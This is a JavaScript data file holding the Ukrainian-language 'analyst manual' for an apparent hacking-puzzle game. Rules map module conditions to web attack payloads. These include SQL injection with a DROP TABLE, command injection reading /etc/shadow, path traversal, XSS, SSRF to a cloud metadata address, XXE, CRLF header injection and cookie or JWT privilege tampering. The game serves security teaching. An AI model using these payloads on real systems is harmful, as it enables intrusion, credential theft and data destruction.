// src/data/manualSections.js

/**
 * Мануал для аналітика - всі модулі з правилами
 * Кожна секція містить:
 * - category: тип модуля
 * - title: заголовок
 * - color: колір для UI (Tailwind класи)
 * - rules: масив правил (рядки або об’єкти з condition/nested/payload)
 */

export const MANUAL_SECTIONS = [
  // ============================================
  // 1. URL ПАРАМЕТРИ (ОНОВЛЕНО)
  // ============================================
  {
    category: 'url',
    title: 'МОДУЛЬ URL-ПАРАМЕТРИ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль показує повний URL з протоколом, шляхом і параметрами. Змінюй тільки частину після "?".',
      'Спочатку визнач кількість параметрів у рядку запиту (після "?") та протокол (HTTP або HTTPS).',
      {
        condition: 'Якщо параметрів БІЛЬШЕ 2 АБО протокол HTTPS:',
        nested: [
          { text: 'Якщо є admin=false → замінити на admin=true.' },
          { text: 'Якщо є role=user → замінити на role=admin.' },
          { text: 'Інакше → додати (або змінити існуючий) параметр debug=1.' }
        ]
      },
      {
        condition: 'Якщо параметрів 1–2 І протокол HTTP:',
        nested: [
          { text: 'Якщо є mode=guest або mode=basic → замінити на mode=superuser.' },
          { text: 'Якщо є access=limited → замінити на access=root.' },
          { text: 'Інакше → додати elevated=true в кінець рядка запиту.' }
        ]
      },
      {
        condition: 'Якщо параметрів НЕМАЄ:',
        payload: 'Додати ?bypass=admin в кінець URL.'
      },
      'Відповідь: повний оновлений URL.'
    ]
  },

  // ============================================
  // 2. HTML КОМЕНТАР (ОНОВЛЕНО)
  // ============================================
  {
    category: 'html',
    title: 'МОДУЛЬ HTML-КОМЕНТАР (ПАРОЛЬ)',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль показує фрагмент HTML-коду з тегами і коментарями.',
      'Порахуй кількість рядків коду й перевір, чи є атрибут id у будь-якому тегі.',
      {
        condition: 'Якщо рядків коду БІЛЬШЕ 5 І є атрибут id:',
        nested: [
          { text: 'Знайди коментар з текстом "TODO:" або "FIXME:".' },
          { text: 'Пароль — це ТРЕТЄ СЛОВО після двокрапки.' }
        ]
      },
      {
        condition: 'Якщо рядків коду 3–5 АБО немає атрибута id:',
        nested: [
          { text: 'Знайди коментар з текстом "DEBUG:".' },
          { text: 'Пароль — це ВСЕ після двокрапки до кінця коментаря.' }
        ]
      },
      {
        condition: 'Якщо рядків коду МЕНШЕ 3:',
        nested: [
          { text: 'Знайди коментар з текстом "PASSWORD:" або "PASS:".' },
          { text: 'Пароль — це все після двокрапки, але БЕЗ ЦИФР (цифри повністю видаляються).' }
        ]
      },
      'Пароль вводиться без лапок і без <!-- -->.'
    ]
  },

  // ============================================
  // 3. COOKIE (ОНОВЛЕНО)
  // ============================================
  {
    category: 'cookie',
    title: 'МОДУЛЬ COOKIE',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль показує заголовок Set-Cookie з параметрами сесії.',
      {
        condition: 'Якщо є прапорці HttpOnly І Secure:',
        nested: [
          { text: 'Якщо role=user → змінити значення на role=superadmin.' },
          { text: 'Якщо access=basic або access=limited → змінити значення на access=unrestricted.' },
          { text: 'Якщо SameSite=Lax → змінити на SameSite=None.' },
          { text: 'Якщо жодне з попередніх не застосовується → додати параметр privilege=high.' }
        ]
      },
      {
        condition: 'Якщо є ТІЛЬКИ HttpOnly (без Secure):',
        nested: [
          { text: 'Якщо role=user → змінити на role=admin.' },
          { text: 'Якщо access=basic → змінити на access=pro.' },
          { text: 'Якщо access=limited → змінити на access=root.' }
        ]
      },
      {
        condition: 'Якщо HttpOnly НЕМАЄ:',
        nested: [
          { text: 'Порахуй кількість символів ";" (крапка з комою) у cookie.' },
          { text: 'Якщо кількість ПАРНА → відповідь має містити role=admin (створи або зміни це поле).' },
          { text: 'Якщо кількість НЕПАРНА → відповідь має містити access=root (створи або зміни це поле).' }
        ]
      },
      {
        condition: 'Якщо імʼя cookie містить "test" або "beta":',
        nested: [
          { text: 'Додатково вважай, що треба додати env=prod.' }
        ]
      },
      'Формат відповіді в грі зазвичай короткий: role=admin або access=root (якщо модуль не просить повну cookie).'
    ]
  },

  // ============================================
  // 4. SQL INJECTION
  // ============================================
  {
    category: 'sql-login',
    title: 'SQL INJECTION: ФОРМА ЛОГІНУ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль показує BACKEND (MySQL/PostgreSQL/MSSQL) і SERVER ID.',
      {
        condition: "Якщо BACKEND = MySQL І SERVER ID містить літеру 'A':",
        payload: "admin' OR '1'='1'--"
      },
      {
        condition: 'Якщо BACKEND = PostgreSQL АБО остання цифра SERVER ID парна:',
        payload: "admin'--"
      },
      {
        condition: 'Якщо BACKEND = MSSQL І SERVER ID починається з цифри:',
        payload: "admin'; DROP TABLE users--"
      },
      {
        condition: 'Інакше:',
        payload: "' OR 1=1--"
      }
    ]
  },

  // ============================================
  // 5. COMMAND INJECTION
  // ============================================
  {
    category: 'cmd',
    title: 'COMMAND INJECTION: УТИЛІТА BACKUP',
    color: 'yellow-300',
    borderColor: 'yellow-700',
    rules: [
      'Модуль імітує утиліту резервного копіювання з параметрами OS, SHELL, PERMISSIONS.',
      {
        condition: 'Якщо OS = Linux І SHELL = Bash:',
        nested: [
          {
            condition: 'Якщо PERMISSIONS = Root:',
            payload: 'file.txt; cat /etc/shadow'
          },
          {
            condition: 'Якщо PERMISSIONS = Standard:',
            payload: 'file.txt && cat /home/*/flag.txt'
          }
        ]
      },
      {
        condition: 'Якщо OS = Windows:',
        payload: 'file.txt & type C:\\flag.txt'
      },
      {
        condition: 'Якщо SHELL = PowerShell:',
        payload: 'file.txt; Get-Content flag.txt'
      }
    ]
  },

  // ============================================
  // 6. PATH TRAVERSAL
  // ============================================
  {
    category: 'path',
    title: 'PATH TRAVERSAL: /etc/passwd або /etc/shadow',
    color: 'red-400',
    borderColor: 'red-700',
    rules: [
      'Склей серійний номер у число: літери = позиція в алфавіті (A=1, B=2, K=11 ...), цифри = їх значення.',
      'Сума = сума всіх символів.',
      'Далі:',
      {
        condition: 'Якщо сума парна:',
        payload: '../../../etc/passwd'
      },
      {
        condition: 'Якщо сума непарна:',
        payload: '../../../../etc/shadow'
      }
    ]
  },

  // ============================================
  // 7. XSS
  // ============================================
  {
    category: 'xss',
    title: 'XSS: ALERT(1)',
    color: 'yellow-300',
    borderColor: 'yellow-700',
    rules: [
      'Модуль імітує поле вводу, значення якого відображається на сторінці.',
      'Якщо фільтрів немає – можна використати <script>alert(1)</script>.',
      {
        payload: '<script>alert(1)</script>'
      },
      {
        text: 'Якщо тег <script> блокується, але HTML не екранується:',
        payload: '"><img src=x onerror=alert(1)>'
      }
    ]
  },

  // ============================================
  // 8. IDOR
  // ============================================
  {
    category: 'idor',
    title: 'IDOR: ЧУЖИЙ ПРОФІЛЬ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'URL містить параметр id або user_id.',
      'Адмін зазвичай має id=1.',
      'Змінити id (або user_id) так, щоб воно вказувало на адміністратора (як правило, 1).',
      'Вводиться повний оновлений URL.'
    ]
  },

  // ============================================
  // 9. JWT
  // ============================================
  {
    category: 'jwt',
    title: 'JWT: ПІДМІНА РОЛІ',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Модуль показує розкодовку JWT-токена (header + payload).',
      'Якщо є "role":"user" → змінити значення на "role":"admin".',
      'У спрощеному варіанті гри достатньо, щоб у відповіді явно була пара role=admin.'
    ]
  },

  // ============================================
  // 10. FILE INCLUDE
  // ============================================
  {
    category: 'file',
    title: 'FILE INCLUDE: config.php',
    color: 'green-400',
    borderColor: 'blue-800',
    rules: [
      'Є параметр file=, треба дістатися до config.php.',
      'Типові варіанти:',
      { payload: '../../config.php' },
      { text: 'або', payload: '../backup/config.php' }
    ]
  },

  // ============================================
  // 11. CSRF TOKEN
  // ============================================
  {
    category: 'csrf',
    title: 'CSRF: ПІДМІНА ТОКЕНА',
    color: 'purple-400',
    borderColor: 'purple-700',
    rules: [
      'Модуль показує CSRF token, його довжину та перший символ.',
      {
        condition: 'Якщо токен 32+ символи І починається з A-F (hex):',
        payload: 'csrf_token=00000000000000000000000000000000'
      },
      {
        condition: 'Якщо токен менше 16 символів:',
        payload: 'csrf_token=admin_bypass_2024'
      },
      {
        condition: 'Якщо токен тільки цифри:',
        payload: 'csrf_token=12345'
      },
      'Інакше параметр csrf_token просто видаляється із запиту.'
    ]
  },

  // ============================================
  // 12. SSRF
  // ============================================
  {
    category: 'ssrf',
    title: 'SSRF: ЗАПИТ ДО ВНУТРІШНІХ РЕСУРСІВ',
    color: 'orange-400',
    borderColor: 'orange-700',
    rules: [
      'Модуль дозволяє ввести URL, який сервер виконає замість користувача.',
      {
        condition: 'Якщо INTERNAL NETWORK = ENABLED:',
        payload: 'http://localhost/admin'
      },
      {
        condition: 'Якщо FIREWALL STATUS = DISABLED:',
        payload: 'http://127.0.0.1:[PORT]/flag'
      },
      {
        condition: 'Інакше:',
        payload: 'http://169.254.169.254/latest/meta-data/'
      }
    ]
  },

  // ============================================
  // 13. XXE
  // ============================================
  {
    category: 'xxe',
    title: 'XXE: XML EXTERNAL ENTITY',
    color: 'pink-400',
    borderColor: 'pink-700',
    rules: [
      'Модуль приймає XML і показує PARSER VERSION та VALIDATION.',
      {
        condition: 'Якщо VERSION < 2.0 І VALIDATION = disabled:',
        payload: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
      },
      {
        condition: 'Інакше:',
        payload: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/resource=flag.txt">]>'
      },
      'Потім у XML вставити &xxe; у потрібне поле.'
    ]
  },

  // ============================================
  // 14. LDAP INJECTION
  // ============================================
  {
    category: 'ldap',
    title: 'LDAP INJECTION: КОРПОРАТИВНА ДИРЕКТОРІЯ',
    color: 'cyan-400',
    borderColor: 'cyan-700',
    rules: [
      'Модуль формує LDAP-фільтр для пошуку в директорії.',
      {
        condition: 'Якщо DIRECTORY TYPE = Active Directory:',
        payload: '*)(objectClass=*'
      },
      {
        condition: 'Якщо DIRECTORY TYPE = OpenLDAP:',
        payload: 'admin)(&(password=*'
      },
      {
        text: 'або',
        payload: '*)(cn=admin'
      }
    ]
  },

  // ============================================
  // 15. NoSQL INJECTION
  // ============================================
  {
    category: 'nosql',
    title: 'NoSQL INJECTION: MongoDB',
    color: 'lime-400',
    borderColor: 'lime-700',
    rules: [
      'Модуль працює поверх MongoDB.',
      {
        condition: 'Якщо поле приймає JSON:',
        payload: '{"$gt": ""} або {"$ne": "wrongpass"}'
      },
      {
        condition: 'Якщо тільки звичайний текст:',
        payload: "admin'||'1'=='1"
      }
    ]
  },

  // ============================================
  // 16. SSTI
  // ============================================
  {
    category: 'ssti',
    title: 'SSTI: TEMPLATE INJECTION',
    color: 'rose-400',
    borderColor: 'rose-700',
    rules: [
      'Модуль відображає введене значення через template engine.',
      {
        condition: 'Якщо Jinja2 (Python):',
        text: 'Спочатку тест: {{7*7}}',
        extra: 'Якщо працює, далі можна цілитися в конфіги/OS.'
      },
      {
        condition: 'Якщо Twig (PHP):',
        payload: '{{_self.env...}}'
      },
      {
        condition: 'Якщо Freemarker (Java):',
        payload: '${"...Execute"?new()("cat flag.txt")}'
      }
    ]
  },

  // ============================================
  // 17. MASS ASSIGNMENT
  // ============================================
  {
    category: 'mass-assign',
    title: 'MASS ASSIGNMENT: ДОДАТКОВІ ПОЛЯ',
    color: 'teal-400',
    borderColor: 'teal-700',
    rules: [
      'Модуль показує JSON-відповідь сервера з полями користувача.',
      {
        condition: 'Якщо є "role":"user" →',
        payload: 'role=admin'
      },
      {
        condition: 'Якщо є "isAdmin":false →',
        payload: 'isAdmin=true'
      },
      {
        condition: 'Якщо є "permissions":[] →',
        payload: 'permissions=["admin"]'
      }
    ]
  },

  // ============================================
  // 18. PROTOTYPE POLLUTION
  // ============================================
  {
    category: 'proto',
    title: 'PROTOTYPE POLLUTION: JavaScript',
    color: 'violet-400',
    borderColor: 'violet-700',
    rules: [
      'JSON обʼєкт буде злитий у глобальний JavaScript-обʼєкт.',
      {
        payload: '{"__proto__": {"isAdmin": true}}'
      },
      {
        text: 'Або через constructor:',
        payload: '{"constructor": {"prototype": {"isAdmin": true}}}'
      }
    ]
  },

  // ============================================
  // 19. RATE LIMIT BYPASS
  // ============================================
  {
    category: 'rate-limit',
    title: 'RATE LIMIT BYPASS: ОБХІД ОБМЕЖЕНЬ',
    color: 'sky-400',
    borderColor: 'sky-700',
    rules: [
      'Модуль працює з заголовками, що впливають на обмеження за IP.',
      {
        condition: 'Якщо X-Forwarded-For підтримується:',
        payload: 'X-Forwarded-For: 1.2.3.4',
        extra: '(у грі IP можна міняти на кожен запит)'
      },
      {
        condition: 'Якщо ні:',
        payload: 'X-Originating-IP: 5.6.7.8',
        extra: 'або зміни User-Agent'
      }
    ]
  },

  // ============================================
  // 20. HTTP HEADER INJECTION
  // ============================================
  {
    category: 'header-inject',
    title: 'HTTP HEADER INJECTION',
    color: 'amber-400',
    borderColor: 'amber-700',
    rules: [
      'Модуль змушує сервер вставити рядок після шляху з URL.',
      {
        condition: 'Якщо WAF = ENABLED:',
        payload: '/home%0aSet-Cookie:admin=true',
        extra: '(інʼєкція тільки через \\n / LF)'
      },
      {
        condition: 'Інакше CRLF інʼєкція:',
        payload: '/home%0d%0aSet-Cookie:%20admin=true'
      }
    ]
  },

  // ============================================
  // 21. BRUTE FORCE PIN: ПОСЛІДОВНІСТЬ
  // ============================================
  {
    category: 'pin-seq',
    title: 'BRUTE FORCE PIN: ПОСЛІДОВНІСТЬ',
    color: 'indigo-400',
    borderColor: 'indigo-700',
    rules: [
      'Модуль складається з трьох етапів. На кожному етапі є дисплей (число 1–4) і чотири PIN-коди, розташовані на позиціях 1–4.',
      'На кожному етапі натискається один PIN за правилами нижче. Будь-яка помилка повертає модуль на Етап 1.',
      {
        condition: 'ЕТАП 1:',
        nested: [
          { text: 'Якщо дисплей = 1 → натиснути PIN на позиції 2.' },
          { text: 'Якщо дисплей = 2 → натиснути PIN на позиції 4.' },
          { text: 'Якщо дисплей = 3 → натиснути найбільший за значенням PIN (при однакових значеннях — найлівіший).' },
          { text: 'Якщо дисплей = 4 → натиснути найменший за значенням PIN (при однакових значеннях — найлівіший).' }
        ]
      },
      {
        condition: 'ЕТАП 2:',
        nested: [
          { text: 'Якщо дисплей = 1 → натиснути PIN на тій самій позиції, що й на Етапі 1.' },
          { text: 'Якщо дисплей = 2 → натиснути PIN з тим самим значенням, що й на Етапі 1 (якщо кілька — найлівіший).' },
          { text: 'Якщо дисплей = 3 → натиснути PIN на позиції 1.' },
          { text: 'Якщо дисплей = 4 → натиснути PIN на позиції, що дорівнює числу на дисплеї Етапу 1.' }
        ]
      },
      {
        condition: 'ЕТАП 3:',
        nested: [
          { text: 'Якщо дисплей = 1 → натиснути PIN з тим самим значенням, що й на Етапі 2 (якщо кілька — найлівіший).' },
          { text: 'Якщо дисплей = 2 → натиснути PIN на тій самій позиції, що й на Етапі 2.' },
          { text: 'Якщо дисплей = 3 → натиснути PIN на позиції, що дорівнює числу на дисплеї Етапу 2.' },
          { text: 'Якщо дисплей = 4 → натиснути PIN з тим самим значенням, що й на Етапі 1.' }
        ]
      },
      'Відповідь у грі: три числа від 1 до 4 (позиції натискань на Етапах 1–3), розділені пробілами, наприклад: "2 4 1".'
    ]
  },

  // ============================================
  // 22. COOKIE-ЛАНЦЮГ
  // ============================================
  {
    category: 'cookie-chain',
    title: 'COOKIE-ЛАНЦЮГ',
    color: 'emerald-400',
    borderColor: 'emerald-700',
    rules: [
      'Модуль складається з трьох послідовних заголовків Set-Cookie: COOKIE #1, COOKIE #2, COOKIE #3.',
      'Після кожного редагування модуль переходить до наступного COOKIE. Помилка на будь-якому кроці повертає до COOKIE #1.',
      {
        condition: 'COOKIE #1:',
        nested: [
          { text: 'Якщо є role=user → змінити на role=admin. Запам’ятати, що змінювалось поле role.' },
          { text: 'Інакше, якщо є access=basic або access=limited → змінити на access=root. Запам’ятати, що змінювалось поле access.' },
          { text: 'Інакше → додати в кінець "; priority=high". Запам’ятати, що змінювалось поле priority.' }
        ]
      },
      {
        condition: 'COOKIE #2:',
        nested: [
          { text: 'Якщо на COOKIE #1 змінювалось role → у COOKIE #2 встановити access=unrestricted (змінити існуюче або додати нове поле access=unrestricted).' },
          { text: 'Якщо на COOKIE #1 змінювалось access → у COOKIE #2 встановити role=superadmin (змінити існуюче або додати нове поле role=superadmin).' },
          { text: 'Якщо на COOKIE #1 змінювалось будь-що інше → додати прапорці HttpOnly і Secure, якщо їх немає.' }
        ]
      },
      {
        condition: 'COOKIE #3:',
        nested: [
          { text: 'Якщо на будь-якій попередній хвилі змінювалось поле role → у COOKIE #3 встановити role=superadmin (перезаписати, якщо є).' },
          { text: 'Якщо на будь-якій попередній хвилі змінювалось поле access → у COOKIE #3 встановити access=root.' },
          { text: 'Якщо змінювалися і role, і access (на різних хвилях або разом) → додатково додати "; audit=enabled".' },
          { text: 'Якщо ні role, ні access раніше не змінювались → перетворити COOKIE #3 на мінімальне значення: "maintenance=true" (інші параметри вважаються скинутими).' }
        ]
      },
      'Відповідь у грі: фінальний вигляд третього заголовка Set-Cookie (COOKIE #3).'
    ]
  }

];

/**
 * Отримати секцію мануалу за категорією
 * @param {string} category - категорія модуля
 * @returns {object|null} - секція мануалу або null
 */
export function getManualSection(category) {
  return MANUAL_SECTIONS.find(section => section.category === category) || null;
}

/**
 * Отримати всі секції мануалу
 * @returns {Array} - всі секції
 */
export function getAllManualSections() {
  return MANUAL_SECTIONS;
}
